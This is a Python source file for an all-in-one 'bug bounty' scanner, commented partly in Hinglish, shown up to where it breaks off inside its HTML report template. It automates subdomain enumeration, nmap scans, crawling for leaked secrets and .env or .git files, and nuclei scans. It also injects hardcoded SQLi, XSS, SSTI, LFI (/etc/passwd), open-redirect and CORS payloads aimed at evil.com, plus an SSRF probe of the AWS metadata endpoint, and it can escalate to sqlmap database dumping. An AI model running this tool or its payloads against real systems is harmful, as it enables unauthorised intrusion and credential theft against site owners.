#!/usr/bin/env python3
"""
MegaBugScanner v3.1 — ALL-IN-ONE (Auto Setup + 12 Engine Scan + Report)
No separate setup.sh needed. Run it, it installs what it needs, then scans.

Usage:
  python3 megascanner.py --setup                    # sirf tools install karo
  python3 megascanner.py -d in-scope-target.com     # auto-setup + full scan
  python3 megascanner.py -d target.com --deep       # deep (sqlmap/dalfox auto)
"""

import argparse
import concurrent.futures
import datetime
import json
import os
import platform
import re
import shutil
import socket
import subprocess
import sys
import threading
import time
from urllib.parse import urlparse, urlunsplit, quote, unquote

# ---------- Windows ANSI colors enable ----------
if platform.system() == "Windows":
    os.system("")

# ---------- requests auto-install ----------
try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    print("[!] Installing requests...")
    subprocess.run([sys.executable, "-m", "pip", "install", "-q", "requests"])
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

# ================= COLORS =================
R, G, Y, B, M, C, X = "\033[91m", "\033[92m", "\033[93m", "\033[94m", "\033[95m", "\033[96m", "\033[0m"
BOLD = "\033[1m"

BANNER = f"""
{BOLD}{M}
╔══════════════════════════════════════════════════════════╗
║  MEGA BUG SCANNER v3.1 — ALL-IN-ONE (Setup + Scan)       ║
║  Auto-install tools | 12 engines | HTML/MD/JSON report   ║
╚══════════════════════════════════════════════════════════╝{X}
"""

# ================= AUTO-SETUP (Linux/Kali) =================
def setup_tools():
    """Installs every tool automatically. Windows pe sirf Python deps."""
    print(f"\n{BOLD}{B}[*] AUTO-SETUP STARTING...{X}")
    if platform.system() != "Linux":
        print(f"{Y}[!] Windows detected - full tools (subfinder/nuclei/ffuf) sirf Kali/Linux pe install hote hain.{X}")
        print(f"{Y}[!] Windows pe scanner Python fallback mode me chalega (crt.sh + brute + crawl + injection).{X}")
        return

    print(f"{B}[*] Installing system packages (sudo password maang sakta hai)...{X}")
    os.system("sudo apt update -y")
    os.system("sudo apt install -y python3-pip git nmap curl jq dnsutils seclists wafw00f")

    print(f"{B}[*] Installing Go tools...{X}")
    os.system("export PATH=$PATH:/root/go/bin:$HOME/go/bin")
    go_tools = {
        "subfinder": "github.com/projectdiscovery/subfinder/v2/cmd/subfinder",
        "dnsx":      "github.com/projectdiscovery/dnsx/cmd/dnsx",
        "httpx":     "github.com/projectdiscovery/httpx/cmd/httpx",
        "nuclei":    "github.com/projectdiscovery/nuclei/v3/cmd/nuclei",
        "katana":    "github.com/projectdiscovery/katana/cmd/katana",
        "ffuf":      "github.com/ffuf/ffuf/v2",
        "dalfox":    "github.com/hahwul/dalfox/v2",
    }
    for name, path in go_tools.items():
        if not shutil.which(name):
            print(f"{C}[i] Installing {name}...{X}")
            os.system(f"go install -v {path}@latest")
        else:
            print(f"{G}[+]{X} {name} already installed")

    os.system("sudo cp /root/go/bin/* /usr/local/bin/ 2>/dev/null")
    os.system("sudo cp $HOME/go/bin/* /usr/local/bin/ 2>/dev/null")

    if shutil.which("nuclei"):
        print(f"{C}[i] Updating nuclei templates (8000+ CVE signatures)...{X}")
        os.system("nuclei -update-templates")

    subprocess.run([sys.executable, "-m", "pip", "install", "-q", "requests"])
    print(f"\n{G}[+] SETUP COMPLETE! Sab tools ready.{X}\n")


def ensure_tools():
    """Scan shuru hone se pehle missing tools check + auto-install (Linux)."""
    if platform.system() != "Linux":
        return
    needed = ["subfinder", "nuclei", "ffuf", "httpx", "dnsx", "katana", "dalfox", "nmap"]
    missing = [t for t in needed if not shutil.which(t)]
    if not missing:
        print(f"{G}[+]{X} All tools present. Full power mode!")
        return
    print(f"{Y}[!] Missing tools: {', '.join(missing)}{X}")
    print(f"{Y}[!] Auto-installing now (pehli baar me ho jayega)...{X}")
    setup_tools()

# ================= PAYLOADS & LISTS =================
SQLI_PAYLOADS = ["'", "\"", "' OR '1'='1", "' OR '1'='1'-- -", "' OR 1=1-- -",
                 "\" OR \"1\"=\"1", "1' AND '1'='1", "1' AND '1'='2",
                 "' UNION SELECT NULL-- -", "'; WAITFOR DELAY '0:0:5'--",
                 "1 AND SLEEP(5)", "1 AND (SELECT 1 FROM (SELECT SLEEP(5))a)-- -",
                 "1 AND 1=1", "1 AND 1=2", "') OR ('1'='1"]

SQLI_ERROR_RE = re.compile(r"(sql syntax|mysql_fetch|you have an error in your sql|unclosed quotation|"
                           r"odbc sql server|postgresql|sqlite_error|quoted string not properly terminated|"
                           r"division by zero|pg_query|ORA-\d{4,5}|SQLSTATE|jdbc|microsoft oledb|"
                           r"incorrect syntax near|syntax error at or near|mysql_.*warning)", re.I)

XSS_PAYLOADS = ['"><svg/onload=alert(1)>', "'><img src=x onerror=alert(1)>",
                "<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
                "javascript:alert(1)//", "\"><img src=x onerror=alert(1)>",
                "<svg/onload=alert(document.domain)>", "'-alert(1)-'", "';alert(1)//"]

SSTI_PAYLOADS = ["{{7*7}}", "${7*7}", "<%= 7*7 %>", "{{7*'7'}}", "#{7*7}"]

LFI_PAYLOADS = ["../../../../etc/passwd", "....//....//....//etc/passwd",
                "..%2f..%2f..%2f..%2fetc%2fpasswd", "/etc/passwd",
                "php://filter/convert.base64-encode/resource=index.php"]

REDIRECT_PAYLOADS = ["//evil.com", "https://evil.com", "/\\evil.com", "https://evil.com%23"]

COMMON_PARAMS = ["id", "page", "cat", "product", "file", "path", "search", "q", "url", "redirect",
                 "next", "return", "user", "name", "order", "sort", "download", "dir", "doc",
                 "include", "template", "callback", "image", "img", "ref", "view", "lang"]

INTERESTING_FILES = [".git/HEAD", ".env", "swagger-ui.html", "swagger/index.html",
                     "v2/api-docs", "v3/api-docs", "openapi.json", "api-docs",
                     "graphql", "api/graphql", "actuator", "actuator/env", "actuator/heapdump",
                     "server-status", ".htaccess", "web.config", "backup.zip", "backup.sql",
                     "dump.sql", "database.sql", "config.php", "phpinfo.php", ".DS_Store",
                     "robots.txt", "security.txt", "crossdomain.xml", "wp-config.php.bak",
                     "index.php.bak", "config.php.bak", ".well-known/security.txt"]

SECRET_PATTERNS = {
    "AWS Access Key": r"AKIA[0-9A-Z]{16}",
    "Google API Key": r"AIza[0-9A-Za-z\-_]{35}",
    "GitHub Token": r"gh[pousr]_[0-9A-Za-z]{36,255}",
    "Slack Token": r"xox[baprs]-[0-9A-Za-z-]{10,250}",
    "Private Key": r"-----BEGIN (RSA |EC |DSA |OPENSSH )?PRIVATE KEY-----",
    "Generic Secret": r"(?i)(api[_-]?key|client[_-]?secret|access[_-]?token|password|passwd)\s*[:=]\s*[\"'][0-9a-zA-Z_\-]{16,}[\"']",
}

TAKEOVER_PROVIDERS = {
    "github.io": "GitHub Pages", "herokuapp.com": "Heroku", "s3.amazonaws.com": "AWS S3",
    "cloudfront.net": "CloudFront", "azurewebsites.net": "Azure", "pantheon.io": "Pantheon",
    "fastly.net": "Fastly", "ghost.io": "Ghost", "surge.sh": "Surge", "bitbucket.io": "Bitbucket",
    "netlify.app": "Netlify", "vercel.app": "Vercel", "readthedocs.io": "ReadTheDocs",
    "statuspage.io": "StatusPage", "cargo.site": "Cargo", "webflow.io": "Webflow",
    "zendesk.com": "Zendesk", "shopify.com": "Shopify", "wordpress.com": "WordPress.com",
}

BUILTIN_SUBS = ["www", "mail", "remote", "blog", "webmail", "server", "ns1", "ns2", "smtp", "secure",
                "vpn", "m", "support", "test", "dev", "staging", "api", "admin", "portal", "shop",
                "ftp", "cloud", "cpanel", "git", "jira", "jenkins", "grafana", "prometheus", "kibana",
                "elastic", "docker", "k8s", "kubernetes", "monitor", "status", "docs", "help", "app",
                "beta", "demo", "internal", "intranet", "old", "new", "backup", "cdn", "static",
                "assets", "media", "img", "images", "css", "js", "auth", "login", "sso", "oauth",
                "pay", "payment", "billing", "checkout", "cart", "tracking", "downloads", "files",
                "upload", "uploads", "data", "db", "mysql", "mongo", "redis", "memcached", "queue",
                "worker", "staging2", "dev2", "test2", "stage", "prod", "production", "live"]

def params_value(url, param):
    for kv in urlparse(url).query.split("&"):
        if "=" in kv:
            k, v = kv.split("=", 1)
            if k == param:
                return unquote(v)
    return None

# ================= MAIN SCANNER =================
class MegaScanner:
    def __init__(self, domain, threads=20, collaborator=None, output="output",
                 deep=False, no_nuclei=False, silent=False):
        self.domain = domain.lower().replace("http://", "").replace("https://", "").rstrip("/")
        self.threads = threads
        self.collaborator = collaborator
        self.deep = deep
        self.no_nuclei = no_nuclei
        self.silent = silent
        self.out = output
        self.start = datetime.datetime.now()
        self.findings = []
        self.subdomains = set()
        self.alive_hosts = []
        self.probed = []
        self.urls = set()
        self.js_urls = []
        self.ports = []
        self.lock = threading.Lock()
        self.UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"
        os.makedirs(self.out, exist_ok=True)

    # ---------------- helpers ----------------
    def log(self, msg, color=C, level="i"):
        if self.silent and level != "f":
            return
        icon = {"i": f"{C}[i]{X}", "+": f"{G}[+]{X}", "!": f"{Y}[!]{X}", "f": f"{R}[!]{X}", "s": f"{B}[*]{X}"}
        print(f"{icon.get(level, '[*]')} {msg}")

    def sh(self, cmd, timeout=180):
        try:
            p = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout)
            return (p.stdout or "") + "\n" + (p.stderr or "")
        except Exception:
            return ""

    def tool(self, name):
        return shutil.which(name) is not None

    def get(self, url, timeout=10, headers=None, allow_redirects=True):
        try:
            h = {"User-Agent": self.UA}
            if headers:
                h.update(headers)
            return requests.get(url, headers=h, timeout=timeout, verify=False, allow_redirects=allow_redirects)
        except Exception:
            return None

    def save(self, name, data):
        with open(os.path.join(self.out, name), "w") as f:
            f.write(data if isinstance(data, str) else "\n".join(data))

    def add_finding(self, severity, category, url, detail, poc=""):
        with self.lock:
            self.findings.append({"severity": severity, "category": category, "url": url,
                                  "detail": detail, "poc": poc})
        col = {"CRITICAL": R, "HIGH": R, "MEDIUM": Y, "LOW": B, "INFO": C}
        print(f"  {col.get(severity, C)}[{severity}]{X} {Y}[{category}]{X} {url}")
        print(f"      {detail}")

    def inject(self, url, param, value):
        p = urlparse(url)
        qs = []
        for kv in p.query.split("&"):
            if "=" in kv:
                k, v = kv.split("=", 1)
                qs.append(f"{k}={quote(value) if k == param else v}")
        return urlunsplit((p.scheme, p.netloc, p.path, "&".join(qs), p.fragment))

    def extract_params(self, url):
        params = {}
        for kv in urlparse(url).query.split("&"):
            if "=" in kv:
                k, v = kv.split("=", 1)
                params[unquote(k)] = unquote(v)
        return params

    def run_stage(self, num, name, func):
        print(f"\n{BOLD}{M}═══ [{num}/12] {name} ═══{X}")
        t0 = time.time()
        try:
            func()
        except Exception as e:
            self.log(f"{name} stage error: {e}", R, "f")
        print(f"  {B}[*]{X} {name} done in {time.time()-t0:.1f}s")

    # ============ STAGE 1: SUBDOMAIN ENUM ============
    def stage_subdomains(self):
        subs = set()
        try:
            r = requests.get(f"https://crt.sh/?q=%25.{self.domain}&output=json", timeout=30)
            for entry in r.json():
                for name in entry.get("name_value", "").split("\n"):
                    name = name.strip().lower()
                    if name.endswith(self.domain) and "*" not in name:
                        subs.add(name)
            self.log(f"crt.sh: {len(subs)} subdomains", G, "+")
        except Exception:
            self.log("crt.sh failed", Y, "!")

        if self.tool("subfinder"):
            out = self.sh(f"subfinder -d {self.domain} -silent -all", 240)
            for l in out.splitlines():
                l = l.strip().lower()
                if l and l.endswith(self.domain):
                    subs.add(l)
            self.log(f"subfinder: {len(subs)} total", G, "+")
        else:
            self.log("subfinder nahi mila (Windows) - builtin brute use hoga", Y, "!")

        wl = "/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt"
        if os.path.exists(wl) and self.tool("dnsx"):
            out = self.sh(f"dnsx -d {self.domain} -w {wl} -silent -retry 1 -o {self.out}/brute.txt", 300)
            if os.path.exists(f"{self.out}/brute.txt"):
                for l in open(f"{self.out}/brute.txt"):
                    l = l.strip().lower()
                    if l:
                        subs.add(l)
                self.log(f"dnsx brute (5000 words): {len(subs)} total", G, "+")
        else:
            def check(s):
                try:
                    socket.gethostbyname(f"{s}.{self.domain}")
                    with self.lock:
                        subs.add(f"{s}.{self.domain}")
                except socket.gaierror:
                    pass
            with concurrent.futures.ThreadPoolExecutor(max_workers=self.threads) as ex:
                ex.map(check, BUILTIN_SUBS)
            self.log(f"builtin brute: {len(subs)} total", G, "+")

        self.subdomains = {s for s in subs if s.endswith(self.domain)}
        self.save("subdomains.txt", sorted(self.subdomains))
        self.log(f"TOTAL SUBDOMAINS: {len(self.subdomains)}", B, "s")
        for s in sorted(self.subdomains)[:15]:
            print(f"    {G}{s}{X}")

    # ============ STAGE 2: PORT SCAN ============
    def stage_ports(self):
        if not self.tool("nmap"):
            self.log("nmap nahi mila - port scan skip (Kali me --setup chalao)", Y, "!")
            return
        hosts = [self.domain] + sorted(self.subdomains)[:8]
        for h in hosts:
            out = self.sh(f"nmap -sV -T4 --top-ports 150 {h} -oN {self.out}/nmap_{h.replace('.','_')}.txt", 300)
            for line in out.splitlines():
                m = re.match(r"^(\d+)/(tcp|udp)\s+open\s+(\S+)\s*(.*)$", line)
                if m:
                    port, svc, ver = m.group(1), m.group(3), m.group(4).strip()
                    self.ports.append(f"{h}:{port} {svc} {ver}")
                    dangerous = ["redis", "mongod", "docker", "memcached", "elasticsearch",
                                 "kibana", "prometheus", "webmin", "mysql", "postgresql", "ms-sql"]
                    if any(d in svc.lower() for d in dangerous):
                        self.add_finding("HIGH", "Exposed Service", f"{h}:{port}",
                                         f"Dangerous service exposed publicly: {svc} {ver}")
        self.save("ports.txt", self.ports)
        self.log(f"Ports found: {len(self.ports)}", B, "s")

    # ============ STAGE 3: HTTP PROBE ============
    def stage_probe(self):
        hosts = [self.domain] + sorted(self.subdomains)
        if self.tool("httpx"):
            self.save("hosts.txt", hosts)
            self.sh(f"httpx -l {self.out}/hosts.txt -silent -title -tech-detect -status-code "
                    f"-location -follow-redirects -json -o {self.out}/httpx.json", 300)
            if os.path.exists(f"{self.out}/httpx.json"):
                for line in open(f"{self.out}/httpx.json"):
                    try:
                        j = json.loads(line)
                        self.probed.append({"url": j.get("url", ""), "status": j.get("status_code"),
                                            "title": j.get("title", ""), "tech": j.get("webserver", "")})
                    except Exception:
                        pass
        else:
            for h in hosts[:20]:
                for scheme in ("https", "http"):
                    r = self.get(f"{scheme}://{h}", timeout=5)
                    if r:
                        self.probed.append({"url": f"{scheme}://{h}", "status": r.status_code,
                                            "title": (re.search(r"<title>(.*?)</title>", r.text or "", re.I | re.S)
                                                      or [""])[0] if re.search(r"<title>(.*?)</title>", r.text or "", re.I | re.S) else "",
                                            "tech": r.headers.get("Server", "")})
        self.alive_hosts = [p["url"] for p in self.probed if p.get("url")]
        for p in self.probed[:20]:
            print(f"    {G}{p['url']}{X} [{p.get('status')}] {str(p.get('title',''))[:40]}")
        self.log(f"Alive hosts: {len(self.alive_hosts)}", B, "s")

    # ============ STAGE 4: WAF DETECT ============
    def stage_waf(self):
        for u in self.alive_hosts[:10]:
            r = self.get(u, timeout=8)
            if not r:
                continue
            waf_hdrs = {"cf-ray": "Cloudflare", "x-sucuri-id": "Sucuri", "x-dotdefender": "DotDefender",
                        "x-akamai": "Akamai", "x-fw-hash": "F5 BIG-IP"}
            for h, name in waf_hdrs.items():
                if h in {k.lower() for k in r.headers}:
                    self.log(f"WAF detected: {name} on {u}", Y, "!")

    # ============ STAGE 5: CRAWL + JS SECRETS ============
    def stage_crawl(self):
        self.save("alive.txt", self.alive_hosts)
        if self.tool("katana"):
            self.sh(f"katana -list {self.out}/alive.txt -jc -kf all -silent -d 3 -o {self.out}/crawl.txt", 420)
        else:
            queue = list(self.alive_hosts[:10]); seen = set()
            while queue and len(seen) < 150:
                u = queue.pop(0)
                if u in seen:
                    continue
                seen.add(u)
                r = self.get(u, timeout=8)
                if not r:
                    continue
                for href in re.findall(r'href=["\']([^"\']+)["\']', r.text or ""):
                    full = href if href.startswith("http") else f"{urlparse(u).scheme}://{urlparse(u).netloc}{href}"
                    if urlparse(full).netloc.endswith(self.domain):
                        seen.add(full.split("#")[0])
                        queue.append(full.split("#")[0])
            self.save("crawl.txt", sorted(seen))
        if os.path.exists(f"{self.out}/crawl.txt"):
            for l in open(f"{self.out}/crawl.txt"):
                l = l.strip()
                if l:
                    self.urls.add(l)
                    if re.search(r"\.js(\?|$)", l, re.I):
                        self.js_urls.append(l)
        self.log(f"URLs crawled: {len(self.urls)} | JS files: {len(self.js_urls)}", B, "s")

        for js in self.js_urls[:40]:
            r = self.get(js, timeout=10)
            if not r:
                continue
            text = r.text or ""
            for name, pat in SECRET_PATTERNS.items():
                for m in re.finditer(pat, text):
                    self.add_finding("HIGH" if name != "Generic Secret" else "MEDIUM",
                                     "Hardcoded Secret in JS", js, f"{name}: {m.group(0)[:40]}...")
            for m in re.finditer(r'''["']((?:/api/|/v\d+/|/graphql|/admin|/user|/auth|/login|/token|/oauth|/upload|/download|/file|/search|/query|/internal|/debug|/health|/metrics|/actuator)[a-zA-Z0-9_\-/?.=&%]*)["']''', text):
                base = f"{urlparse(js).scheme}://{urlparse(js).netloc}"
                self.urls.add(base + m.group(1))
                self.log(f"JS endpoint: {base}{m.group(1)}", C, "i")

    # ============ STAGE 6: DIR FUZZ + INTERESTING FILES ============
    def stage_fuzz(self):
        targets = self.alive_hosts[:5] or [f"https://{self.domain}"]
        for base in targets:
            for f in INTERESTING_FILES:
                r = self.get(f"{base}/{f}", timeout=6)
                if not r or r.status_code not in (200, 301, 302):
                    continue
                text = (r.text or "")[:4000]
                sev, det = "INFO", f"Found: /{f} [{r.status_code}]"
                if f == ".git/HEAD" and "ref: refs/heads" in text:
                    sev, det = "CRITICAL", "Git repo exposed - source code leak! git-dumper se dump karo"
                elif f == ".env" and "=" in text and ("APP_KEY" in text or "DB_" in text or "SECRET" in text.upper()):
                    sev, det = "CRITICAL", ".env exposed - DB credentials / API keys leak"
                elif f.startswith("swagger") or f in ("api-docs", "openapi.json", "v2/api-docs"):
                    sev, det = "MEDIUM", "API documentation exposed - attack surface mil gaya"
                elif f == "graphql":
                    sev, det = "MEDIUM", "GraphQL endpoint found - introspection test karo"
                elif f.startswith("actuator"):
                    sev, det = "HIGH", "Spring Boot Actuator exposed - env/heapdump sensitive data"
                elif f == "phpinfo.php":
                    sev, det = "HIGH", "phpinfo() exposed - server config disclosure"
                elif f in ("backup.zip", "backup.sql", "dump.sql", "database.sql", "config.php.bak"):
                    sev, det = "HIGH", f"Backup/source file exposed: /{f}"
                elif f == "server-status":
                    sev, det = "MEDIUM", "Apache server-status exposed - request logs leak"
                elif f == "robots.txt":
                    for line in text.splitlines():
                        if line.lower().startswith(("disallow", "allow")):
                            path = line.split(":", 1)[-1].strip()
                            if path and path != "/":
                                self.add_finding("INFO", "Robots Disallowed", f"{base}{path}",
                                                 "Hidden path from robots.txt - manually check karo")
                    continue
                self.add_finding(sev, "Interesting File", f"{base}/{f}", det)

        wl = "/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt"
        if self.tool("ffuf") and os.path.exists(wl):
            for base in targets[:2]:
                fp = f"{self.out}/ffuf_{urlparse(base).netloc.replace('.','_')}.json"
                self.sh(f"ffuf -u {base}/FUZZ -w {wl} -mc 200,204,301,302,307,401,403 "
                        f"-t {self.threads} -o {fp} -of json -s", 300)
                if os.path.exists(fp):
                    try:
                        j = json.load(open(fp))
                        for r_ in j.get("results", []):
                            url = r_.get("url", "")
                            self.urls.add(url)
                            if r_.get("status") == 401:
                                self.add_finding("MEDIUM", "Auth Protected", url, "401 - bypass try karo (method override / X-Forwarded-For)")
                            elif r_.get("status") == 403:
                                self.add_finding("LOW", "Forbidden", url, "403 - exists (403->200 bypass test)")
                    except Exception:
                        pass
        self.log(f"Total URLs: {len(self.urls)}", B, "s")

    # ============ STAGE 7: NUCLEI ============
    def stage_nuclei(self):
        if self.no_nuclei or not self.tool("nuclei"):
            self.log("nuclei nahi mila - Kali me --setup chalao (ya --no-nuclei use karo)", Y, "!")
            return
        self.save("all_urls.txt", sorted(self.urls) or self.alive_hosts)
        self.sh(f"nuclei -l {self.out}/all_urls.txt -severity low,medium,high,critical "
                f"-jsonl -o {self.out}/nuclei.jsonl -stats -silent", 900)
        if os.path.exists(f"{self.out}/nuclei.jsonl"):
            for line in open(f"{self.out}/nuclei.jsonl"):
                try:
                    j = json.loads(line)
                    info = j.get("info", {})
                    self.add_finding(info.get("severity", "INFO").upper(),
                                     "Nuclei: " + info.get("name", "template"),
                                     j.get("matched-at", ""), info.get("description", ""),
                                     j.get("curl-command", ""))
                except Exception:
                    pass

    # ============ STAGE 8: INJECTION SUITE ============
    def stage_injection(self):
        targets = set()
        for u in self.urls:
            if "?" in u and urlparse(u).netloc.endswith(self.domain):
                targets.add(u)
        for base in self.alive_hosts[:6]:
            for p in COMMON_PARAMS:
                targets.add(f"{base}/?{p}=1")
        targets = list(targets)[:120]
        self.log(f"Injection targets: {len(targets)}", B, "s")

        def test_url(url):
            params = self.extract_params(url)
            if not params:
                return
            for param in list(params.keys())[:4]:
                self.test_sqli(url, param)
                self.test_xss(url, param)
                self.test_ssti(url, param)
                self.test_lfi(url, param)
                self.test_redirect(url, param)
                self.test_cors(url.split("?")[0])
                if self.collaborator:
                    self.test_ssrf(url, param)

        with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex:
            ex.map(test_url, targets)

    def test_sqli(self, url, param):
        for payload in SQLI_PAYLOADS:
            u = self.inject(url, param, payload)
            r = self.get(u, timeout=8)
            if not r:
                continue
            text = r.text or ""
            if SQLI_ERROR_RE.search(text):
                self.add_finding("HIGH", "SQL Injection (error-based)", u,
                                 f"DB error on param '{param}' with: {payload}")
                if self.deep and self.tool("sqlmap"):
                    self.sh(f"sqlmap -u '{u}' --batch --dbs --random-agent --timeout 15 "
                            f"-o {self.out}/sqlmap_{param}.txt", 600)
                return
            if "sleep" in payload.lower() or "waitfor" in payload.lower():
                t0 = time.time()
                self.get(u, timeout=15)
                if time.time() - t0 >= 4:
                    self.add_finding("CRITICAL", "SQL Injection (time-based blind)", u,
                                     f"Delay {time.time()-t0:.1f}s on param '{param}' - blind SQLi confirmed")
                    return
        orig = params_value(url, param)
        if orig and orig.isdigit():
            t1 = self.get(self.inject(url, param, f"{orig} AND 1=1"), timeout=8)
            t2 = self.get(self.inject(url, param, f"{orig} AND 1=2"), timeout=8)
            if t1 and t2 and abs(len(t1.text) - len(t2.text)) > 50:
                self.add_finding("MEDIUM", "SQL Injection (boolean-based)", url,
                                 f"AND 1=1 / AND 1=2 responses differ on '{param}' - sqlmap se verify karo")

    def test_xss(self, url, param):
        for payload in XSS_PAYLOADS:
            u = self.inject(url, param, payload)
            r = self.get(u, timeout=8)
            if not r:
                continue
            marker = payload.split(">")[0].split("//")[0]
            if marker and marker in (r.text or ""):
                sev = "HIGH" if ("<script>" in payload or "svg" in payload) else "MEDIUM"
                self.add_finding(sev, "Reflected XSS", u,
                                 f"Payload reflected unescaped on param '{param}': {payload}",
                                 f"PoC: <script>alert(document.domain)</script>")
                return
        if self.deep and self.tool("dalfox"):
            self.sh(f"dalfox url '{url}' --silence --skip-bav -o {self.out}/dalfox.txt", 300)

    def test_ssti(self, url, param):
        for payload in SSTI_PAYLOADS:
            u = self.inject(url, param, payload)
            r = self.get(u, timeout=8)
            if not r:
                continue
            text = r.text or ""
            if (payload == "{{7*7}}" and "49" in text) or \
               (payload == "${7*7}" and "49" in text) or \
               (payload == "{{7*'7'}}" and "7777777" in text) or \
               (payload == "<%= 7*7 %>" and "49" in text):
                self.add_finding("CRITICAL", "SSTI (Server-Side Template Injection)", u,
                                 f"Template math evaluated on param '{param}' with: {payload}")

    def test_lfi(self, url, param):
        if param not in ("file", "path", "page", "dir", "doc", "include", "template", "download"):
            return
        for payload in LFI_PAYLOADS:
            u = self.inject(url, param, payload)
            r = self.get(u, timeout=8)
            if not r:
                continue
            text = r.text or ""
            if ("root:" in text and "/bin/" in text) or text.strip().startswith("PD9waHA"):
                self.add_finding("HIGH", "Local File Inclusion", u,
                                 f"/etc/passwd readable via param '{param}' - RCE possible via log poisoning")
                return

    def test_redirect(self, url, param):
        if param not in ("url", "redirect", "next", "return", "ref", "callback", "goto", "dest"):
            return
        for payload in REDIRECT_PAYLOADS:
            u = self.inject(url, param, payload)
            r = self.get(u, timeout=8, allow_redirects=False)
            if r and "evil.com" in r.headers.get("Location", ""):
                self.add_finding("MEDIUM", "Open Redirect", u,
                                 f"Redirect to attacker domain via param '{param}' -> Location: {r.headers.get('Location')}")

    def test_cors(self, base):
        r = self.get(base, timeout=8, headers={"Origin": "https://evil.com"})
        if not r:
            return
        aca = r.headers.get("Access-Control-Allow-Origin", "")
        acc = r.headers.get("Access-Control-Allow-Credentials", "")
        if aca == "https://evil.com" and acc.lower() == "true":
            self.add_finding("HIGH", "CORS Misconfiguration", base,
                             "Reflects arbitrary Origin WITH credentials - attacker user data steal kar sakta hai")
        elif aca == "*" and acc.lower() == "true":
            self.add_finding("MEDIUM", "CORS Misconfiguration", base,
                             "ACAO:* with credentials - invalid config")

    def test_ssrf(self, url, param):
        if param not in ("url", "uri", "path", "dest", "redirect", "image", "img", "src", "link", "load"):
            return
        u = self.inject(url, param, "http://169.254.169.254/latest/meta-data/")
        r = self.get(u, timeout=8)
        if r and r.status_code == 200 and ("ami-id" in (r.text or "").lower() or "instance-id" in (r.text or "").lower()):
            self.add_finding("CRITICAL", "SSRF (Cloud Metadata)", u,
                             "AWS metadata endpoint reachable - IAM credentials at risk!")
        if self.collaborator:
            u2 = self.inject(url, param, self.collaborator)
            self.get(u2, timeout=8)
            self.add_finding("INFO", "SSRF (callback sent)", u2,
                             f"Request sent to {self.collaborator} - interactsh me check karo")

    # ============ STAGE 9: SUBDOMAIN TAKEOVER ============
    def stage_takeover(self):
        if not self.tool("dig"):
            self.log("dig nahi mila - takeover check skip", Y, "!")
            return
        for sub in sorted(self.subdomains):
            out = self.sh(f"dig +short CNAME {sub}", 10)
            cname = out.strip().lower().rstrip(".")
            if not cname:
                continue
            for provider_domain, provider in TAKEOVER_PROVIDERS.items():
                if provider_domain in cname:
                    self.add_finding("MEDIUM", "Potential Subdomain Takeover", f"https://{sub}",
                                     f"CNAME -> {cname} ({provider}) - nuclei takeover template se verify karo")

    # ============ STAGE 10: REPORT ============
    def generate_report(self):
        ts = self.start.strftime("%Y%m%d_%H%M%S")
        tag = re.sub(r'[^a-zA-Z0-9]', '_', self.domain)
        base = f"{self.out}/{tag}_{ts}"

        json.dump({"target": self.domain, "scan_start": str(self.start),
                   "scan_end": str(datetime.datetime.now()),
                   "subdomains": sorted(self.subdomains), "ports": self.ports,
                   "urls": sorted(self.urls), "findings": self.findings},
                  open(f"{base}.json", "w"), indent=4)

        with open(f"{base}_poc.txt", "w") as f:
            for fnd in self.findings:
                if fnd["poc"]:
                    f.write(f"# {fnd['severity']} [{fnd['category']}] {fnd['url']}\n{fnd['poc']}\n\n")

        sev_order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "INFO": 4}
        md = [f"# Bug Bounty Report: {self.domain}", "",
              f"**Scan Date:** {self.start}  ", f"**Findings:** {len(self.findings)}  ",
              f"**Subdomains:** {len(self.subdomains)}  ", f"**URLs:** {len(self.urls)}", "",
              "## Summary", ""]
        counts = {}
        for f_ in self.findings:
            counts[f_["severity"]] = counts.get(f_["severity"], 0) + 1
        for s in ("CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"):
            if s in counts:
                md.append(f"- **{s}:** {counts[s]}")
        md += ["", "## Subdomains"] + [f"- {s}" for s in sorted(self.subdomains)]
        md += ["", "## Open Ports"] + [f"- {p}" for p in self.ports]
        md += ["", "## Findings", ""]
        for f_ in sorted(self.findings, key=lambda x: sev_order.get(x["severity"], 9)):
            md += [f"### [{f_['severity']}] {f_['category']}",
                   f"- **URL:** `{f_['url']}`", f"- **Detail:** {f_['detail']}",
                   f"- **PoC:** {f_['poc'] or 'N/A'}", ""]
        open(f"{base}.md", "w").write("\n".join(md))

        rows = ""
        for f_ in sorted(self.findings, key=lambda x: sev_order.get(x["severity"], 9)):
            col = {"CRITICAL": "#dc3545", "HIGH": "#ff8800", "MEDIUM": "#ffc107",
                   "LOW": "#0dcaf0", "INFO": "#6c757d"}.get(f_["severity"], "#6c757d")
            rows += f"""<tr><td><span style="background:{col};color:#fff;padding:2px 10px;border-radius:10px">{f_['severity']}</span></td>
            <td>{f_['category']}</td><td><code>{f_['url']}</code></td><td>{f_['detail']}</td></tr>"""
        subs = "".join(f"<li>{s}</li>" for s in sorted(self.subdomains)) or "<li>None</li>"
        ports = "".join(f"<li>{p}</li>" for p in self.ports) or "<li>None</li>"
        html = f"""<!DOCTYPE html><html><head><meta charset="UTF-8"><title>MegaScan - {self.domain}</title>
<style>
body{{font-family:'Segoe UI',sans-serif;margin:30px;background:#0f172a;color:#e2e8f0}}
h1{{color:#38bdf8;border-bottom:2px solid #38bdf8;padding-bottom:8px}}
h2{{color:#a78bfa;margin-top:35px}}
table{{border-collapse:collapse;width:100%}}th,td{{border:1px solid #334155;padding:8px;font-size:13px;text-align:left}}
th{{background:#1e293b}}code{{background:#1e293b;padding:2px 5px;border-radius:4px;color:#fbbf24}}
.stats{{display:flex;gap:15px;margin:15px 0}}.stat{{background:#1e293b;padding:12px 20px;border-radius:8px;text-align:center}}
.stat b{{display:block;font-size:26px;color:#38bdf8}}
</style></head><body>
<h1>🛡 Mega Bug Scanner Report</h1>
<p><b>Target:</b> {self.domain} | <b>Date:</b> {self.start}</p>
<div class="stats">
